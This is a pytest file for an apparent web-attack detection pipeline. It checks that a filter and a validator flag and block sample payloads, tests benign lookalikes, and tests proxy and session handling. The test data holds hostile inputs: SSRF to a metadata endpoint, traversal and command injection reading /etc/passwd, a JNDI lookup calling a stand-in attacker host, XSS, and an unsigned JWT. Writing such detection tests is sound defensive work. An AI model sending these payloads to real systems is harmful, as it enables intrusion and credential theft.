from datetime import datetime, timedelta, timezone
import importlib
from pathlib import Path
import sys

from fastapi.testclient import TestClient

from config import Settings
from models import RawLogEvent, SLMVerdict
from rag.retriever import ReadOnlyRAGRetriever
from tier1_filter import Tier1Filter
from validator import PolicyValidator

BASE_TS = datetime(2026, 12, 27, 16, 0, 0, tzinfo=timezone.utc)


def _ts(offset_sec: float = 0.0) -> str:
    return (BASE_TS + timedelta(seconds=offset_sec)).isoformat().replace("+00:00", "Z")


def _ev(
    rid: str,
    endpoint: str = "/api/v1/customers",
    query: str = "",
    headers: dict[str, str] | None = None,
    ip: str = "198.51.100.10",
    offset_sec: float = 0.0,
) -> RawLogEvent:
    return RawLogEvent(
        request_id=rid,
        timestamp=_ts(offset_sec),
        client_ip=ip,
        method="GET",
        endpoint=endpoint,
        query_params=query,
        headers=headers if headers is not None else {"user-agent": "Mozilla/5.0"},
        body_preview="",
        status_code=200,
        response_size_bytes=240,
    )


def test_owasp_top10_detection_rag_and_validator():
    cases = [
        (
            "ssrf",
            "url=http://169.254.169.254/latest/meta-data/",
            None,
            "ssrf_internal_target",
            "web_exploit",
            "T1190",
        ),
        (
            "traversal",
            "file=../../../etc/passwd",
            None,
            "path_traversal",
            "web_exploit",
            "T1190",
        ),
        (
            "cmdi",
            "host=example.com;+cat+/etc/passwd",
            None,
            "cmd_injection",
            "cmd_injection",
            "T1059",
        ),
        (
            "ssti",
            "name={{7*7}}",
            None,
            "ssti_template",
            "web_exploit",
            "T1190",
        ),
        (
            "jndi",
            "q=${jndi:ldap://evil.example/a}",
            None,
            "ssti_template",
            "web_exploit",
            "T1190",
        ),
        (
            "xss",
            "q=<script>alert(1)</script>",
            None,
            "xss_script_payload",
            "web_exploit",
            "T1190",
        ),
        (
            "jwt_none",
            "limit=1",
            {"user-agent": "Mozilla/5.0", "authorization": "Bearer eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.."},
            "jwt_alg_none_tamper",
            "auth_abuse",
            "T1550",
        ),
    ]

    val = PolicyValidator(["127.0.0.0/8", "::1/128", "10.0.0.0/24"])
    low_verdict = SLMVerdict(
        risk_score=10,
        is_malicious=False,
        attack_type="Benign",
        prompt_injection_detected=False,
        mitre_attack_id="",
        evidence="Normal",
        recommended_action="ALLOW",
        proposed_rule="",
    )

    for idx, (label, query, hdrs, expected_tok, expected_cat, expected_mitre) in enumerate(cases):
        t1 = Tier1Filter(Settings()).evaluate(
            _ev(f"p17-{label}", query=query, headers=hdrs, ip=f"198.51.100.{20 + idx}")
        )
        assert t1 is not None, f"Failed to escalate {label}"
        assert expected_tok in t1.features.suspicious_tokens, f"{label}: {t1.features.suspicious_tokens}"

        _, cats = ReadOnlyRAGRetriever._build_sanitized_query_and_categories(t1)
        assert expected_cat in cats, f"{label}: {cats}"

        out = val.validate(t1, low_verdict)
        assert out.validator_decision == "OVERRIDDEN_DETERMINISTIC_EXPLOIT"
        assert out.mitre_attack_id == expected_mitre
        assert out.recommended_action == "BLOCK_IP"


def test_owasp_benign_lookalikes_dropped():
    benign = [
        _ev("p17-b1", query="next=https://portal.acme.local/docs", ip="10.0.1.61"),
        _ev("p17-b2", query="price=10*20", ip="10.0.1.62"),
        _ev("p17-b3", query="file=report_v1..v2.pdf", ip="10.0.1.63"),
    ]
    for ev in benign:
        assert Tier1Filter(Settings()).evaluate(ev) is None


def test_trusted_proxy_xff_enforcement(tmp_path: Path):
    target_dir = str(Path("/app/target-api"))
    if target_dir not in sys.path:
        sys.path.insert(0, target_dir)
    import main as target_main

    importlib.reload(target_main)
    target_main.app.state.db_path = str(tmp_path / "p17_customers.db")
    target_main.app.state.redis_url = "redis://127.0.0.1:6399/0"
    target_main.app.state.log_stream_key = "soc:logs:p17"

    captured_ips: list[str] = []

    class _CaptureShipper:
        async def start(self) -> None:
            pass

        async def stop(self) -> None:
            pass

        def enqueue_nowait(self, record: dict) -> None:
            captured_ips.append(record["client_ip"])

    with TestClient(target_main.app) as client:
        target_main.app.state.shipper = _CaptureShipper()

        # Default '*' honors XFF
        target_main.app.state.trusted_proxy_cidrs = "*"
        client.get("/api/v1/products", headers={"X-Forwarded-For": "198.51.100.99"})
        assert captured_ips[-1] == "198.51.100.99"

        # Strict trusted proxy CIDR ignores spoofed XFF from untrusted peer
        target_main.app.state.trusted_proxy_cidrs = "10.0.0.0/8"
        client.get("/api/v1/products", headers={"X-Forwarded-For": "198.51.100.99"})
        assert captured_ips[-1] != "198.51.100.99"


def test_actor_session_correlation_defeats_ip_rotation():
    f = Tier1Filter(Settings())
    last = None
    # 5 paginated requests from 5 DISTINCT IPs sharing x-session-id
    for i in range(5):
        last = f.evaluate(
            _ev(
                f"p17-sess-{i}",
                query=f"limit=5&offset={i * 5}",
                headers={"user-agent": "Mozilla/5.0", "x-session-id": "sess-rot-1"},
                ip=f"198.51.100.{100 + i}",
                offset_sec=i * 20.0,
            )
        )
    assert last is not None
    assert last.window.unique_offsets_5m == 5
    assert any(r.startswith("pagination_scraping:") for r in last.tier1_reasons)
